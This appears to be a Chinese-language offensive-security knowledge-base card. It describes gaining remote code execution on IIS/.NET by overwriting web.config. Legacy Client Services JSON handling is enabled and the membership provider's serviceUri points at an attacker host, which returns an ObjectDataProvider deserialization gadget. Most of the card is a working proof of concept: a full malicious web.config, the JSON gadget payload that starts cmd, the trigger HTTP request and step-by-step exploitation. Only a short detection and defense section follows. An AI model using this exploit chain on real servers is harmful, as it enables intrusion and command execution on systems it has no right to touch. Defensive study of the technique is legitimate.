---
id: web-dotnet-iis-webconfig-client-services-json-appservice-deserialization
title: web.config 启用 Legacy ClientServices JSON + membership serviceUri 指向攻击者：POST Authentication_JSON_AppService.axd/login 触发 ObjectDataProvider 反序列化 RCE
type: scenario
domain: web
path: web/dotnet/iis
technique: webconfig-client-services-json-appservice-axd-objectdataprovider
tags:
- iis
- dotnet
- webconfig
- deserialization
- objectdataprovider
- client-services
- aspnet-membership
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:35:23+08:00'
  notes: 已对照 content.md 核对：1.4 节 web.config（authenticationService、UseLegacyClientServicesJsonHandling、ClientFormsAuthenticationMembershipProvider serviceUri=http://attacker.com/payload?）、ObjectDataProvider JSON 载荷、POST /testwebconfig/Authentication_JSON_AppService.axd/login 请求体均与原文一致；Profile_JSON_AppService.axd/Role_JSON_AppService.axd 说明一致；原文载荷用单引号写法已注明；未本机复现。
url: /docs/web/dotnet/iis/web-dotnet-iis-webconfig-client-services-json-appservice-deserialization/
draft: false
kb_aliases:
- JSON_AppService.axd 反序列化
- Authentication_JSON_AppService.axd
- UseLegacyClientServicesJsonHandling
- ClientFormsAuthenticationMembershipProvider
- web.config 反序列化 ObjectDataProvider
- Profile_JSON_AppService.axd
---

## 一句话结论

能写应用根目录 web.config 时，可启用 ASP.NET Client Services 并指定 `ClientFormsAuthenticationMembershipProvider`：把 `serviceUri` 改成攻击者地址并打开 `aspnet:UseLegacyClientServicesJsonHandling`，再 POST 到 `Authentication_JSON_AppService.axd/login`，服务器会向攻击者 URL 取 JSON 并用旧版处理逻辑按 `__type` 反序列化，攻击者返回 ObjectDataProvider 载荷即可执行命令。

## 原理

- **web.config 配置**（三块）：
  - `<system.web.extensions><scripting><webServices><authenticationService enabled="true" requireSSL="false" /></webServices></scripting></system.web.extensions>` 打开认证 Web 服务（`Authentication_JSON_AppService.axd` 可用）；
  - `<appSettings><add key="aspnet:UseLegacyClientServicesJsonHandling" value="true" /></appSettings>` 让 Client Services 的 JSON 响应走旧版（带类型解析）处理；
  - `<system.web><membership defaultProvider="ClientAuthenticationMembershipProvider"><providers><add name="ClientAuthenticationMembershipProvider" type="System.Web.ClientServices.Providers.ClientFormsAuthenticationMembershipProvider, System.Web.Extensions, ..." serviceUri="http://attacker.com/payload?" /></providers></membership></system.web>` 把这个 provider 的后端指向攻击者。
- **触发**：向 `POST /<app>/Authentication_JSON_AppService.axd/login` 发送 `Content-Type: application/json;charset=UTF-8` 的 `{"userName":"foo","password":"bar","createPersistentCookie":false}`。服务端 provider 按 `serviceUri` 请求攻击者的 `http://attacker.com/payload`，把返回内容当 JSON 用 Client Services 的 JSON 处理（`UseLegacyClientServicesJsonHandling=true`）解析。
- **反序列化**：攻击者页面返回的 JSON 带 `__type`（ObjectDataProvider 链）：`System.Windows.Data.ObjectDataProvider` 的 `MethodName=Start`，`ObjectInstance` 是 `System.Diagnostics.Process`，`StartInfo` 设 `FileName=cmd`、`Arguments=/c calc` → 解析实例化即启动进程，实现 RCE。
- **为什么是“已知的反序列化问题”**：旧版 Client Services JSON 处理允许 `__type` 指定任意类型（与 JavaScriptSerializer/__type 一类类型注入），配合 ObjectDataProvider gadget 触发 `Process.Start`。
- **其他入口**：原文提到 `Profile_JSON_AppService.axd`、`Role_JSON_AppService.axd` 也可能利用，但需在 web.config 启用并调用相应方法触发。

## 触发条件

- 能写/覆盖 IIS 应用根目录的 `web.config`（任意文件上传/任意写），`system.web.extensions`、`appSettings`、`membership` 节未被锁定。
- 目标为 .NET Framework 4.x，含 System.Web.Extensions；PresentationFramework 等 gadget 程序集可用（GAC）。
- 服务器能访问攻击者 `serviceUri`（出网）。
- 原应用被覆盖 web.config 后仍能响应（判断是否破坏）。

## 利用步骤

1. 准备 web.config：打开 `authenticationService`、设 `aspnet:UseLegacyClientServicesJsonHandling=true`、把 membership 默认 provider 设为 `ClientFormsAuthenticationMembershipProvider` 且 `serviceUri` 指向攻击者。
2. 在攻击者服务器托管 payload 页面（返回 ObjectDataProvider JSON）。
3. 上传/覆盖目标应用根目录的 web.config。
4. 发送 POST 到 `/testwebconfig/Authentication_JSON_AppService.axd/login`（Content-Type: application/json）触发。
5. 观察目标是否执行（calc/回连）；可按原文扩展到 Profile/Role JSON AppService。

## PoC

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
    <system.web.extensions>
        <scripting>
            <webServices>
                <authenticationService enabled="true" requireSSL="false" />
            </webServices>
        </scripting>
    </system.web.extensions>

    <appSettings>
        <add key="aspnet:UseLegacyClientServicesJsonHandling" value="true" />
    </appSettings>

    <system.web>
        <membership defaultProvider="ClientAuthenticationMembershipProvider">
            <providers>
                <add name="ClientAuthenticationMembershipProvider" type="System.Web.ClientServices.Providers.ClientFormsAuthenticationMembershipProvider, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" serviceUri="http://attacker.com/payload?" />
            </providers>
        </membership>
    </system.web>
</configuration>
```

```json
{
    "__type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
    "MethodName": "Start",
    "ObjectInstance": {
        "__type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
        "StartInfo": {
            "__type": "System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
            "FileName": "cmd",
            "Arguments": "/c calc"
        }
    }
}
```

```http
POST /testwebconfig/Authentication_JSON_AppService.axd/login HTTP/1.1
Host: victim.com
Content-Length: 72
Content-Type: application/json;charset=UTF-8

{"userName":"foo","password":"bar","createPersistentCookie":false}
```

原文载荷中的 `__type` 使用单引号写法（等价 JSON）；未在本机复现。

## 变体与关联

- 反序列化 gadget 通用机制：[[web-dotnet-deser-javascriptserializer-simpletyperesolver-objectdataprovider-rce]]（JavaScriptSerializer + SimpleTypeResolver 的 `__type`）、[[web-dotnet-deser-ajaxpro-cve-2021-23758-objectdataprovider]]、Breeze/JSON.NET 等 ObjectDataProvider 同类卡。
- 同为空目录 web.config 的其它执行路径：[[web-dotnet-iis-webconfig-handler-self-execution]]（web.config 自解析）、[[web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command]]、[[web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal]]、[[web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover]]。
- 变体：`Profile_JSON_AppService.axd` / `Role_JSON_AppService.axd`（需启用并调对方法）；`serviceUri` 的 URL 末尾问号按原文保留。

## 检测与防御

- 限制 web.config 可写；锁定 `membership`/`appSettings`/`system.web.extensions` 配置节。
- 监控 web.config 中出现 `ClientFormsAuthenticationMembershipProvider`、`UseLegacyClientServicesJsonHandling`、非预期的 `serviceUri`。
- 对 `*_JSON_AppService.axd` 的异常请求（内网服务发起的 /login）告警；限制服务器出网。
- 升级 .NET 后用非 legacy JSON 处理；不要把 Client Services provider 指向不可信 URL。
